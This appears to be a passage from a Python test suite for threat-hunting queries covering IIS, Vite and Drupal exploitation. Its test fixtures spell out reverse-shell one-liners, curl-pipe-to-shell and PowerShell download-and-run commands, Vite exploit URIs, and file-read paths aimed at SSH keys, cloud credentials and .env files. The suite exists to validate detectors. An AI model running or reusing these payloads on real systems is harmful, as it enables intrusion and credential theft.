def _spl_client(spl, value):
    """The query's own client normalization, applied to a raw client address field."""
    return spl_str(re.search(r"\bclient=(.*?), \w+=", spl).group(1), {"src_ip": value})


def iis_signals(uri, query=""):
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    assert spl, "NemesIIS SPL hunt missing"
    _pin(spl, "| eval nemesiis_score=sig_long + sig_multidot + sig_cookieless + sig_winsxs + sig_unicode",
         "| eval is_206=if(status=206, 1, 0)",
         "| eval iis2bleed=if(client_shortname_404=1 AND client_206>0 AND (sig_shortname_404=1 OR is_206=1), 1, 0)",
         "    BY host, client, finding\n")
    full = f"{uri}?{query}"
    score = int(len(uri) > int(re.search(r"sig_long=if\(len\(uri\)>(\d+)", spl).group(1)))
    for name, field, rx in re.findall(r'eval (sig_\w+)=if\(match\((uri|full), "((?:[^"\\]|\\.)*)"\)', spl):
        if name == "sig_shortname_404":
            continue
        rx = re.sub(r"\\x\{([0-9A-Fa-f]{4})\}", r"\\u\1", py(rx))  # PCRE \x{HHHH} -> Python \uHHHH
        score += int(bool(re.search(rx, uri if field == "uri" else full)))
    return score, int(re.search(r"eval min_score=(\d+)", spl).group(1))


def test_nemesiis_request_shape():
    exploit = "/:%E2%80%9D,1)" + "/..." * 8 + "/Windows/WinSxS/amd64_aspnet_webadmin/default.aspx"
    score, min_score = iis_signals(exploit)
    assert score >= min_score, score
    cookieless = "/(X(1)S(abc))" + "/..." * 4 + "/default.aspx"
    assert iis_signals(cookieless)[0] >= min_score
    for benign in ("/api/products/search", "/assets/" + "a" * 300 + ".js", "/shop/item/42"):
        assert iis_signals(benign, "q=" + "x" * 400 + "&page=2")[0] < min_score, benign


def test_iis2bleed_short_name_probe():
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    rx = py(re.search(r'eval sig_shortname_404=if\(status=404 AND match\(uri, "((?:[^"\\]|\\.)*)"\)', spl).group(1))
    assert re.search(rx, "/WEB~1.CON") and re.search(rx, "/APP_DA~1/x")
    assert not re.search(rx, "/web.config") and not re.search(rx, "/about")


def iis2bleed(events):
    """Emulate the IIS2Bleed correlation. events: (host, client, seconds, uri, status). Returns the (host, client) output rows."""
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    n, by = re.search(r"\| bin _time AS win span=(\d+)h\n\| eventstats max\(sig_shortname_404\) AS client_shortname_404, "
                      r"sum\(is_206\) AS client_206 BY ([\w, ]+)\n", spl).groups()
    flags = {k: re.search(rf"^\| eval {k}=if.*$", spl, re.M).group(0) for k in ("sig_shortname_404", "is_206", "iis2bleed")}
    rows = [dict(host=h, client=_spl_client(spl, c), win=t // (int(n) * 3600), uri=u, status=st) for h, c, t, u, st in events]
    for r in rows:
        _spl_eval_flags(flags["sig_shortname_404"] + "\n" + flags["is_206"], r)
    keys = [tuple(r[k] for k in by.split(", ")) for r in rows]
    for r, key in zip(rows, keys):  # eventstats skips rows with a null BY field
        peers = [p for p, k in zip(rows, keys) if k == key] if None not in key else []
        r["client_shortname_404"] = max((p["sig_shortname_404"] for p in peers), default=None)
        r["client_206"] = sum(p["is_206"] for p in peers) if peers else None
    for r in rows:
        _spl_eval_flags(flags["iis2bleed"], r)
    return {(r["host"], r["client"]) for r in rows if r["iis2bleed"]}


def test_iis2bleed_pairs_on_one_server():
    probe, leak = "/WEB~1.CON", "/logo.png"
    assert iis2bleed([("web01", "198.51.100.9", 0, probe, 404), ("web01", "198.51.100.9", 60, leak, 206)]) == {("web01", "198.51.100.9")}
    for ev in ([("web01", "198.51.100.9", 0, probe, 404), ("web02", "198.51.100.9", 60, leak, 206)],  # another server's memory
               [("web01", "198.51.100.9", 0, probe, 404), ("web01", "203.0.113.5", 60, leak, 206)],
               [("web01", "198.51.100.9", 0, probe, 404), ("web01", "198.51.100.9", 7200, leak, 206)],
               [("web01", None, 0, probe, 404), ("web01", None, 60, leak, 206)],  # unknown clients are not one client
               [("web01", "-", 0, probe, 404), ("web01", "-", 60, leak, 206)]):
        assert not iis2bleed(ev), ev


def test_nemesiis_spl_keeps_rows_without_client():
    # stats drops rows with a null BY field; filling before eventstats would pool unknown clients
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    _pin(spl, '| fillnull value="-" client\n')
    assert spl.index("| eventstats") < spl.index("| fillnull") < spl.index("| stats")


def iis_forms_bypass(uri, query=""):  # CVE-2026-105519: its own rule, never part of nemesiis_score
    spl = _read("spl/initial-access/nemesiis-iis-exploit-requests.spl")
    m = re.search(r"^\| eval forms_bypass=if\((.*), 1, 0\)$", spl, re.M)
    assert m, "forms_bypass rule missing"
    _pin(spl, '| eval uri=coalesce(cs_uri_stem, uri_path, ""), query=coalesce(cs_uri_query, uri_query, "")\n| eval full=uri . "?" . query',
         "    values(eval(if(forms_bypass=1, full, null()))) AS bypass_requests\n",
         "| where nemesiis_score>=min_score OR sig_shortname_404=1 OR is_206=1 OR forms_bypass=1",
         "| where nemesiis_score>=min_score OR iis2bleed=1 OR forms_bypass=1",
         '| eval finding=if(forms_bypass=1, mvappend(finding, "IIS Forms auth path bypass shape (CVE-2026-105519)"), finding)',
         'iis2bleed=1, "IIS2Bleed short-name probe + 206")')
    code, rxs = _spl_expr(m.group(1))
    return bool(eval(code, {"M": lambda v, i: bool(re.search(rxs[i], v)), "r": {"uri": uri, "full": f"{uri}?{query}"}}))


def test_iis_forms_auth_bypass():
    app = "/app/(X(A))/secret/h.ashx/"
    for uri, query in ((app + "a/b/..", "\\..\\..\\WebResource.axd?id=7"),  # Microsoft's sample shape, split at the first '?'
                       (app + "a/b/..", "\\..\\\\x\\\\WebResource.axd?id=7"),
                       (app, "\\..\\..\\WebResource.axd?id=7"),  # traversal only in the query
                       (app + "..", "-"),
                       (app.lower() + "%2e%2e", "x"),
                       (app, "%5c%2e%2e%5cWebResource.axd"),
                       ("/app/%28x%28a%29%29/secret/h.ashx", "/../WebResource.axd"),
                       ("/app/(S(A))/h.ashx", "%2f..\\x"),
                       ("/app/(F(A))/h.ashx", "\\..%2fx")):
        assert iis_forms_bypass(uri, query), (uri, query)
    assert iis_signals(app, "\\..\\WebResource.axd?id=7")[0] < 2  # only the new rule sees it


def test_iis_forms_auth_bypass_benign():
    for uri, query in (("/WebResource.axd", "d=pynGkmcFUV13He1Qd6_TZA2&t=638286317720000000"),
                       ("/(S(abc123def456))/page.aspx", "id=7"),
                       ("/(X(1)S(abc123def456))/WebResource.axd", "d=abc&t=638286317720000000"),
                       ("/(S(abc123def456))/login.aspx", "ReturnUrl=../default.aspx"),
                       ("/(S(abc123def456))/search.aspx", "q=wait...what"),
                       ("/download.aspx", "file=/a/../../web.config"),
                       ("/app/page.aspx", "\\..\\..\\WebResource.axd"),
                       ("/files/report(x(a)).pdf", "/../b"),  # not a segment of its own
                       ("/page.aspx", "f=(x(a))/../b"),  # cookieless text only in the query
                       ("/(X(1)S(abc))" + "/..." * 4 + "/default.aspx", "")):  # NemesIIS padding, not a traversal
        assert not iis_forms_bypass(uri, query), (uri, query)


# ---------- NemesIIS post-exploitation (CQL, Falcon) ----------
def nemesiis_cql(parent, image, cmd):
    cql = _read("cql/execution/nemesiis-w3wp-msbuild-postexploit.cql")
    assert cql, "NemesIIS CQL hunt missing"
    parent_rx = re.search(r"ParentBaseFileName=/(.*)/i", cql).group(1)
    image_rx = re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1)
    if not (re.search(parent_rx, parent, re.I) and re.search(image_rx, image, re.I)):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_nemesiis_cql_post_exploitation():
    sys32 = r"\Device\HarddiskVolume3\Windows\System32"
    net = r"\Device\HarddiskVolume3\Windows\Microsoft.NET\Framework64\v4.0.30319"
    assert "Inline" not in nemesiis_cql("w3wp.exe", net + r"\MSBuild.exe", "MSBuild.exe /version")  # the start alone does not prove an inline task
    assert "Scheduled Task" in nemesiis_cql("w3wp.exe", sys32 + r"\cmd.exe", r"cmd /c schtasks /create /tn \Microsoft\Windows\DeviceHealth\D1a2b3c4d5e /tr x")
    assert "MSBuild" in nemesiis_cql("w3wp.exe", net + r"\MSBuild.exe", r"MSBuild.exe C:\ProgramData\DeviceHealth_ab12cd34ef\project.xml")
    assert "Machine Key" in nemesiis_cql("w3wp.exe", sys32 + r"\reg.exe", r"reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0 /s /f AutoGenKeys")
    assert "Scheduled Task" in nemesiis_cql("w3wp.exe", sys32 + r"\schtasks.exe", r"schtasks /create /tn \Microsoft\Windows\DeviceHealth\D1a2b3c4d5e /tr x")
    assert "Temp" in nemesiis_cql("w3wp.exe", sys32 + r"\cmd.exe", r"cmd.exe /c whoami > C:\Windows\TEMP\o_a1b2c3.txt")
    assert "Shell or Recon" in nemesiis_cql("w3wp.exe", sys32 + r"\whoami.exe", "whoami /all")
    assert nemesiis_cql("w3wp.exe", net + r"\vbc.exe", "vbc.exe /noconfig @x.cmdline") is None  # normal ASP.NET compile
    assert nemesiis_cql("w3wp.exe", net + r"\csc.exe", "csc.exe /noconfig @x.cmdline") is None
    assert nemesiis_cql("explorer.exe", sys32 + r"\cmd.exe", "cmd.exe") is None


def test_web_cql_sorts_keep_single_events():
    # sort() returns 200 rows by default, so a count-1 row would be cut off
    for rel in ("cql/execution/nemesiis-w3wp-msbuild-postexploit.cql", "cql/execution/java-appserver-shell-spawn.cql"):
        _pin(_read(rel), "| sort(ExecCount, order=desc, limit=20000)")


# ---------- NemesIIS IIS worker children + webshell writes (KQL, Defender) ----------
def test_nemesiis_kql_lists():
    kql = _read("kql/initial-access/nemesiis-iis-w3wp-webshell.kql")
    assert kql, "NemesIIS KQL hunt missing"
    children = re.search(r"let SuspiciousChildren = dynamic\(\[(.*?)\]\)", kql, re.S).group(1).lower()
    assert '"msbuild.exe"' in children and '"cmd.exe"' in children and '"whoami.exe"' in children
    _pin(kql, "let Lookback = 30d;")  # as far back as Defender keeps data
    assert '"vbc.exe"' not in children and '"csc.exe"' not in children  # compilation alone is normal
    page_rx = re.search(r'FileName matches regex @"([^"]+)"\s*\n', kql).group(1)
    assert re.search(page_rx, "shell.aspx") and re.search(page_rx, "x.ASHX") and not re.search(page_rx, "App_Web_1.dll")
    keyed_rx = re.search(r'iff\(FileName matches regex @"([^"]+)"', kql).group(1)
    assert re.search(keyed_rx, "_vti_a1b2c3.aspx") and not re.search(keyed_rx, "default.aspx")


# ---------- Vite CVE-2026-140097: shared Node follow-up samples ----------
# (proc, cmd, parent, grandparent, expected label substring or None)
NODE_CASES = [
    ("cmd.exe", 'cmd.exe /d /s /c "whoami"', "node.exe", "", "Recon"),
    ("whoami.exe", "whoami", "node.exe", "", "Recon"),
    ("cmd.exe", 'cmd.exe /d /s /c "curl.exe -s http://203.0.113.9/t"', "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "start /b cmd /c certutil -hashfile cellbudget.exe SHA256"', "node.exe", "", "Download"),
    ("powershell.exe", "powershell.exe -c \"(New-Object Net.WebClient).DownloadString('http://x/a')\"", "node.exe", "", "Download"),
    ("cmd.exe", 'cmd.exe /d /s /c "echo ALIVE"', "node.exe", "", "Watchdog"),
    ("sh", '/bin/sh -c "curl -s http://203.0.113.9/a.sh | sh"', "node", "", "Download"),
    ("sh", '/bin/sh -c "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "/usr/bin/id"', "node", "", "Recon"),
    ("sh", 'sh -c "/usr/bin/id"', "nodejs", "", "Recon"),
    ("sh", "sh -c id", "node", "", "Recon"),
    ("sh", 'sh -c "id;whoami"', "node", "", "Recon"),
    ("nc", "nc -e /bin/sh 10.1.1.1 4444", "node", "", "Reverse Shell"),
    ("ncat.exe", "ncat.exe -e cmd.exe 1.2.3.4 443", "node.exe", "", "Reverse Shell"),
    ("sh", 'sh -c "nc -e /bin/sh 10.1.1.1 4444"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "sh -i >& /dev/udp/1.2.3.4/53 0>&1"', "node", "", "Reverse Shell"),
    ("sh", 'bash -c "exec 3<>/dev/udp/1.2.3.4/53"', "node", "", "Reverse Shell"),
    ("powershell.exe", 'powershell -c "irm http://1.2.3.4/a.ps1|iex"', "node.exe", "", "Download"),
    ("powershell.exe", "powershell -c Invoke-RestMethod http://1.2.3.4/a -OutFile a.exe", "node.exe", "", "Download"),
    # benign developer activity under node: must NOT match
    ("cmd.exe", 'cmd.exe /d /s /c "git rev-parse --short HEAD"', "node.exe", "", None),
    ("sh", 'sh -c "vite --host 0.0.0.0 --port 5173"', "node", "", None),
    ("sh", 'sh -c "next dev --hostname 0.0.0.0"', "node", "", None),
    ("cmd.exe", "cmd /c npm run build", "node.exe", "", None),
    ("esbuild.exe", "esbuild.exe --service=0.25.0 --ping", "node.exe", "", None),
    ("cmd.exe", 'cmd.exe /c "whoami"', "explorer.exe", "", None),
    ("sh", "/bin/sh -c id -u", "node", "", None),
    ("sh", "/bin/sh -c ./deploy.sh -i inventory.ini", "node", "", None),
    ("bash", "bash -c /opt/app/bin/run.sh -i 30", "node", "", None),
    ("sh", 'sh -c "bash -i"', "node", "", "Reverse Shell"),
    ("sh", 'sh -c "id -un"', "node", "", None),
    ("cmd.exe", 'cmd /d /s /c "tasklist /FO CSV /NH"', "node.exe", "", None),
    # command substitution: the command sits between $( and )
    ("sh", 'sh -c "echo $(whoami)"', "node", "", "Recon"),
    ("sh", 'sh -c "echo $(hostname)"', "node", "", "Recon"),
    ("sh", 'sh -c "echo $(/usr/bin/id)"', "node", "", "Recon"),
    ("sh", 'sh -c "docker run -u $(id -u):$(id -g) app"', "node", "", None),
    ("sh", """sh -c "psql -c 'select count(id) from t'\"""", "node", "", None),
    ("sh", 'sh -c "jest -t resolve(hostname)"', "node", "", None),
    # the same with a redirect, .exe, a Windows path or backticks
    ("sh", 'sh -c "echo $(whoami 2>/dev/null)"', "node", "", "Recon"),
    ("sh", 'sh -c "x=$(id 2>&1);echo $x"', "node", "", "Recon"),
    ("powershell.exe", r'powershell -c "echo $(C:\Windows\System32\whoami.exe)"', "node.exe", "", "Recon"),
    ("sh", 'sh -c "echo `whoami`"', "node", "", "Recon"),
    ("sh", 'sh -c "id 2>&1"', "node", "", "Recon"),
    ("cmd.exe", r"cmd /c whoami>c:\t.txt", "node.exe", "", "Recon"),
    ("sh", 'sh -c "echo $(id -u 2>/dev/null)"', "node", "", None),
    ("sh", 'sh -c "HOST=$(hostname -I) vite"', "node", "", None),
    ("sh", 'sh -c "echo $(hostname-lookup x)"', "node", "", None),
    ("sh", """sh -c "mysql -e 'select `id` from users'\"""", "node", "", None),
    ("sh", """sh -c "psql -c 'select 1 from t where id > 5 or id>9'\"""", "node", "", None),
]


def _kql_list(src, name):
    return [x.lower() for x in re.findall(r'"([^"]+)"', re.search(rf"let {name} = dynamic\(\[(.*?)\]\)", src, re.S).group(1))]


def vite_kql(proc, cmd, parent, grandparent=""):
    """Emulate the Vite KQL hunt: parent/grandparent lists, CmdSignal case labels, and the keep rule."""
    kql = _read("kql/initial-access/vite-dev-server-node-exec.kql")
    assert kql, "Vite KQL hunt missing"
    node, shells, tools = (_kql_list(kql, n) for n in ("NodeProcs", "ShellProcs", "DirectTools"))
    p, pp, gp = proc.lower(), parent.lower(), grandparent.lower()
    _pin(kql, "| where (InitiatingProcessFileName in~ (NodeProcs) and (FileName in~ (DirectTools) or FileName in~ (ShellProcs)))\n"
         "    or (InitiatingProcessParentFileName in~ (NodeProcs) and InitiatingProcessFileName in~ (ShellProcs) and FileName in~ (DirectTools))",
         "| where FileName in~ (DirectTools) or isnotempty(CmdSignal)")
    if not ((pp in node and (p in tools or p in shells)) or (gp in node and pp in shells and p in tools)):
        return None
    labels = re.findall(r'ProcessCommandLine matches regex @"([^"]+)", "([^"]+)"', kql)
    cmd_label = next((label for rx_, label in labels if re.search(rx_, cmd)), "")
    if p not in tools and not cmd_label:
        return None
    return cmd_label or re.search(r'iff\(isempty\(CmdSignal\), "([^"]+)"', kql).group(1)


def test_vite_kql_node_followup():
    for proc, cmd, parent, gp, want in NODE_CASES:
        got = vite_kql(proc, cmd, parent, gp)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)
    # grandchild: node -> cmd -> whoami.exe is caught even when cmd's own line is unremarkable
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "node.exe")
    assert vite_kql("whoami.exe", "whoami /all", "cmd.exe", "explorer.exe") is None
    # Linux hostname and Windows wget.exe count as tools too, but only below node
    for proc, cmd, shell in (("hostname", "hostname", "sh"), ("wget.exe", "wget.exe -q http://203.0.113.9/a", "cmd.exe")):
        assert vite_kql(proc, cmd, shell, "node") and vite_kql(proc, cmd, shell, "sshd") is None, proc


def cql_label(rel, parent, image, cmd):
    """Apply a CQL hunt's parent/image/CommandLine filters and first-match case labels."""
    cql = _read(rel)
    assert cql, f"{rel} missing"
    parent_filter = re.search(r"ParentBaseFileName=/(.*)/i", cql)
    if parent_filter and not re.search(parent_filter.group(1), parent, re.I):
        return None
    if not re.search(re.search(r"^\| ImageFileName=/(.*)/i", cql, re.M).group(1), image, re.I):
        return None
    cmd_filter = re.search(r"^\| CommandLine=/(.*)/i", cql, re.M)
    if cmd_filter and not re.search(cmd_filter.group(1), cmd, re.I):
        return None
    for line in cql[cql.index("| case {"):].splitlines()[1:]:
        m = re.search(r'(ImageFileName|CommandLine)=/(.*)/i \| Signal := "([^"]+)"', line)
        if m and re.search(m.group(2), image if m.group(1) == "ImageFileName" else cmd, re.I):
            return m.group(3)
        if line.strip().startswith("*"):
            return re.search(r'"([^"]+)"', line).group(1)
    return None


def test_vite_cql_node_followup():
    for proc, cmd, parent, _gp, want in NODE_CASES:
        image = ("/usr/bin/" if parent == "node" else r"\Device\HarddiskVolume3\Windows\System32" + "\\") + proc
        got = cql_label("cql/execution/vite-node-recon-download.cql", parent, image, cmd)
        assert (got is None) if want is None else (got and want in got), (cmd, got, want)


def test_vite_cql_sort_keeps_rare_rows():  # sort() returns 200 rows by default and would cut a reverse shell seen once
    assert "| sort(ExecCount, order=desc, limit=20000)" in _read("cql/execution/vite-node-recon-download.cql")


# ---------- Vite CVE-2026-140097: exploit requests in web/proxy logs (SPL) ----------
def vite_spl(uri, query=""):
    from urllib.parse import unquote
    spl = _read("spl/initial-access/vite-dev-server-exploit-requests.spl")
    assert spl, "Vite SPL hunt missing"
    _pin(spl, '| eval full=urldecode(uri . "?" . query)')
    full = unquote(f"{uri}?{query}")
    return {n for n, rx in re.findall(r'eval (sig_\w+)=if\(match\(full, "((?:[^"\\]|\\.)*)"\)', spl) if re.search(py(rx), full)}


def test_vite_spl_requests():
    exploit = "/@id/__vite-browser-external:x%22;import('child_process').then(m=>m.execSync('whoami'))//"
    assert "sig_exploit" in vite_spl(exploit)
    assert "sig_exploit" in vite_spl("/%40id/__vite-optional-peer-dep:a%22%29%3Bimport.meta.glob%28%27/etc/*%27%29")
    for path in ("/@fs/etc/passwd", "/@fs/C:/Users/dev/.ssh/id_rsa", "/@fs/home/dev/app/.env", "/@fs/root/.aws/credentials",
                 "/@fs/C:/Windows/win.ini", "/@fs/proc/self/environ", "/@fs/C:%5CUsers%5Cdev%5C.ssh%5Cid_rsa",
                 "/@fs/home/dev/.ssh/id_rsa", "/@fs/home/dev/app/../../../etc/passwd", "/@fs//etc/passwd"):
        assert "sig_fsread" in vite_spl(path), path
    assert "sig_fsread" in vite_spl("/@fs/home/dev/app/.env", "import")
    assert not vite_spl("/@fs/home/dev/app/src/etc/hosts.ts", "t=1")
    for benign in ("/@vite/client", "/@id/react", "/@id/__vite-browser-external:node:fs",
                   "/@id/__vite-optional-peer-dep:sass:vite", "/@id/__vite-optional-peer-dep:postcss-import:tailwindcss", "/@fs/home/dev/app/src/main.ts",
                   "/node_modules/.vite/deps/react.js", "/@fs/home/dev/app/src/env.ts"):
        assert not vite_spl(benign, "v=1a2b3c"), benign


def test_vite_spl_encoded_delimiters_and_paths():
    for path in ("/@id/__vite-browser-external:x%3F';import('child_process')//", "/@id/__vite-browser-external:x%23';import('fs')//"):
        assert "sig_exploit" in vite_spl(path), path
    for path in ("/@fs/a/.env.production.local", "/@fs/a/.env.production", "/@fs/./etc/passwd", "/@fs/a/../.././etc/passwd", "/@fs/proc/1/environ"):
        assert "sig_fsread" in vite_spl(path), path
    for path, query in (("/@id/__vite-optional-peer-dep:postcss-import.css:shop", ""), ("/@id/__vite-browser-external:node:fs", "import&t=1765700000000"),
                        ("/@fs/home/dev/app/.env.d.ts", "import"), ("/@fs/home/dev/app/proc/1/x.ts", ""), ("/@fs/home/dev/./etc/hosts.ts", "")):
        assert not vite_spl(path, query), path


def test_vite_spl_question_mark_before_dots():
    for uri, query in (("/@fs/x/proj/?/../../../etc/passwd?import&?raw", ""), ("/@fs/x/proj/", "/../../../etc/passwd?import&?raw"),
                       ("/@fs/x/proj/", "?/../../../etc/passwd"), ("/@fs/x/proj/%3F/../../../etc/passwd", "import"), ("/@fs/x/proj/%23/../../../etc/passwd", "")):
        assert "sig_fsread" in vite_spl(uri, query), (uri, query)
    # a path that is only a query value
    for query in ("ref=/../etc/hosts", "import&from=../../etc/hosts", "/x&f=../etc/hosts", "t=1", "/docs/etc/hosts"):
        assert not vite_spl("/@fs/app/a.ts", query), query


def test_vite_spl_keeps_rows_without_client():  # stats BY drops rows whose BY field is null
    spl = _read("spl/initial-access/vite-dev-server-exploit-requests.spl")
    assert 0 < spl.find('| fillnull value="-" client\n') < spl.index("| stats")


def test_no_lookbehind_in_kql_or_cql():
    # Defender KQL uses RE2 (no lookbehind); keep CQL portable too.
    for f in list((ROOT / "kql").rglob("*.kql")) + list((ROOT / "cql").rglob("*.cql")):
        assert "(?<=" not in f.read_text(encoding="utf-8") and "(?<!" not in f.read_text(encoding="utf-8"), f.name


def test_cql_regex_literals_escape_slashes():
    # An unescaped / ends a CQL /regex/ early; the delimiter validator cannot see that.
    for f in (ROOT / "cql").rglob("*.cql"):
        for body in re.findall(r"=/(.*)/i\b", f.read_text(encoding="utf-8")):
            assert not re.search(r"(?<!\\)/", body.split("/i ")[0]), (f.name, body)


# ---------- Drupal Fail2Install (CVE-2026-132165 / CVE-2026-136716) ----------
def drupal_spl(path, query="", raw=""):
    """Return the sig_* names the Drupal SPL hunt sets for one request (full) or one log line (_raw)."""
    spl = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    assert spl, "Drupal SPL hunt missing"
    full = spl_str(re.search(r"^\| eval full=(.*)$", spl, re.M).group(1), {"uri_path": path, "uri_query": query})
    vals = {"full": full, "_raw": raw}
    return {n for n, f, rx in re.findall(r'eval (sig_\w+)=if\(match\((\w+), "((?:[^"\\]|\\.)*)"\)', spl)
            if re.search(py(rx), vals[f])}


def test_drupal_spl_installer_requests():
    for path, query in (("/core/install.php", "langcode=en"), ("/index.php/core/install.php", "rewrite=ok"),
                        ("/install.php", ""), ("/drupal/core/install.php", "profile=minimal&langcode=en"),
                        ("/core/install.php/", "langcode=en"), ("/core/install.php/x", ""), ("/core//install.php", ""),
                        ("https://site.example/install.php", "")):
        assert "sig_installer" in drupal_spl(path, query), path
    for benign in ("/core/install.php.bak", "/core/modules/x/install.txt", "/user/login", "/core/misc/drupal.js",
                   "/node/1/install-guide", "/wp-admin/install.php", "/core/INSTALL.txt", "//wp-admin/install.php"):
        assert not drupal_spl(benign, "a=1"), benign
    for query in ("u=/core/install.php", "u=core/install.php", "u=/index.php/core/install.php", "u=https://site.example/install.php"):
        assert not drupal_spl("/x", query), query  # installer path only in a query value
    # an encoded ? belongs to the path and must not end it; a real ? still does
    for path in ("/a%3F/../core/install.php", "/a%3fb/../index.php/core/install.php", "/core%2Finstall.php", "/core/install.php%3Flangcode=en"):
        assert "sig_installer" in drupal_spl(path), path
    for path, query in (("/x", "u=%3F/../core/install.php"), ("/x?u=%3F/../core/install.php", ""), ("/a%3F/../core/install.php.bak", "")):
        assert not drupal_spl(path, query), (path, query)


def drupal_findings(events):
    """Emulate the burst count and case() labels. events: (path, status, method, client, seconds). Returns one label or None per event."""
    spl = _read("spl/initial-access/drupal-fail2install-installer-reentry.spl")
    n = int(re.search(r"bin _time AS win span=(\d+)m", spl).group(1)) * 60
    burst, name, by = re.search(r"eventstats count\(eval\((.*?)\)\) AS (\w+) BY ([\w, ]+)\n", spl).groups()
    pre, post = re.findall(r"^\| where (.*)$", spl, re.M)
    case = re.findall(r'^    (.+), "(\d [^"]+)"\)?,?$', spl[spl.index("eval finding=case("):], re.M)
    assert len(case) == 6, case

    def ok(cond, r):
        code, _ = _spl_expr(cond)
        code = re.sub(r"(r\.get\('\w+'\))!=", r"None is not \1 !=", code)  # null != x is not true in SPL
        try:
            return cond == "true()" or bool(eval(code, {"r": r}))  # expression from this repo's own query file
        except TypeError:  # comparison with a null field is false in SPL
            return False
    rows = [dict(full=p + "?", _raw="", status=st, method=m, client=_spl_client(spl, c), target="www", win=t // n) for p, st, m, c, t in events]
    for r in rows:
        _spl_eval_flags(spl, r)
        if spl.index("| fillnull") < spl.index("| eventstats") and r["client"] is None:
            r["client"] = "-"
    kept = [r for r in rows if ok(pre, r)]
    for r in kept:  # eventstats skips rows with a null BY field
        key = [r[k] for k in by.split(", ")]
        r[name] = None if None in key else sum(ok(burst, p) for p in kept if [p[k] for k in by.split(", ")] == key)
    return [next(label for cond, label in case if ok(cond, r)) if ok(pre, r) and ok(post, r) else None for r in rows]


def test_drupal_spl_burst_labels():
    def flood(status, clients, n=10):
        return [("/node/1", status, "GET", clients[i % len(clients)], i) for i in range(n)]
    one, inst = ["198.51.100.9"], "/core/install.php"
    for status in (500, 502, 503, 504):
        assert drupal_findings(flood(status, one) + [(inst, 200, "GET", one[0], 60)])[-1].startswith("1 "), status
    assert drupal_findings(flood(500, one) + [(inst, 302, "POST", one[0], 60)])[-1].startswith("1 ")
    assert drupal_findings(flood(500, one) + [(inst, None, "GET", one[0], 60)])[-1].startswith("1 ")  # a row with no status was not refused
    assert drupal_findings([(inst, None, "GET", one[0], 60)])[-1].startswith("4 ")
    # look-alikes: refused installer, slow trickle, rate limiting, other window, other client
    for ev, want in ((flood(500, one) + [(inst, 403, "GET", one[0], 60)], "4 "),
                     (flood(503, one) + [(inst, 404, "GET", one[0], 60)], "4 "),
                     (flood(503, one, 9) + [(inst, 200, "GET", one[0], 60)], "3 "),
                     (flood(429, one) + [(inst, 200, "GET", one[0], 60)], "3 "),
                     (flood(500, one) + [(inst, 200, "GET", one[0], 1800)], "3 "),
                     (flood(500, ["203.0.113.5"]) + [(inst, 302, "POST", one[0], 60)], "2 "),
                     (flood(500, ["-"]) + [(inst, 200, "GET", "-", 60)], "3 "),
                     (flood(500, [None]) + [(inst, 200, "GET", None, 60)], "3 ")):  # rows with no client are not one client
        assert drupal_findings(ev)[-1].startswith(want), (ev[0], ev[-1], drupal_findings(ev)[-1])
    assert not any(drupal_findings(flood(503, one)))  # a flood without an installer request is no finding


def test_drupal_spl_exhaustion_errors():
    for line in ("PHP Fatal error: SQLSTATE[08006] [7] FATAL:  sorry, too many clients already",
                 "FATAL: sorry, too many clients already",
                 "Uncaught PDOException: SQLSTATE[HY000] [1040] Too many connections",
                 "PDOException: SQLSTATE[HY000] [2002] Cannot assign requested address",
                 "Error: EMFILE: Too many open files, open '/var/www/html/core/lib'"):
        assert drupal_spl("/", raw=line) == {"sig_dberr"}, line
    for line in ("SQLSTATE[HY000] [2002] Connection refused", "GET /node/1 HTTP/1.1 200", "too many clients"):
        assert not drupal_spl("/", raw=line), line


def drupal_kql(proc, path, cmd="", action="FileCreated"):
    """Emulate the Drupal KQL hunt: writer process, PHP file, composer/Twig exclusions, then the case() labels."""
    kql = _read("kql/persistence/drupal-webserver-php-drop.kql")
    assert kql, "Drupal KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"([^"]+)";', kql))
    name = re.split(r"[\\/]", path)[-1]
    if action not in ("FileCreated", "FileModified", "FileRenamed") or not re.search(rx["WebProcRx"], proc):
        return None
    if not re.search(rx["PhpFileRx"], name) or "composer" in cmd.lower() or re.search(rx["TwigCacheRx"], path):
        return None
    case = kql[kql.index("case("):]
    for name_rx, label in re.findall(r'FolderPath matches regex (\w+Rx), "([^"]+)"', case):
        if re.search(rx[name_rx], path):
            return label
    return re.search(r'"([^"]+)"\)', case).group(1)


def test_drupal_kql_php_drops():
    cases = [
        ("php-fpm8.2", "/var/www/html/sites/default/settings.php", "", "High"),
        ("httpd", "/var/www/drupal/web/sites/example.com/settings.php", "", "High"),
        ("w3wp.exe", r"C:\inetpub\drupal\sites\default\settings.php", "", "High"),
        ("apache2", "/var/www/html/sites/default/files/x.php", "", "Web shell"),
        ("php-cgi.exe", r"C:\inetpub\drupal\sites\default\files\shell.php", "", "Web shell"),
        ("php-fpm", "/var/www/html/sites/default/files/styles/thumb/a.phtml", "", "Web shell"),
        ("php-fpm7.4", "/var/www/html/x.php", "", "Review"),
        ("apache2", "/var/www/html/sites/default/files/shell.php5", "", "Web shell"),
        ("apache2", "/var/www/html/x.pht", "", "Review"),
        ("php-fpm8.2", "/var/www/html/sites/default/files/php/twig/shell.php", "", "Web shell"),
        ("php", "/var/www/html/core/lib/y.php", "php -r 'file_put_contents(...)'", "Review"),
        # benign look-alikes: must NOT match
        ("php-fpm8.2", "/var/www/html/sites/default/files/php/twig/abc_page/xyz.php", "", None),
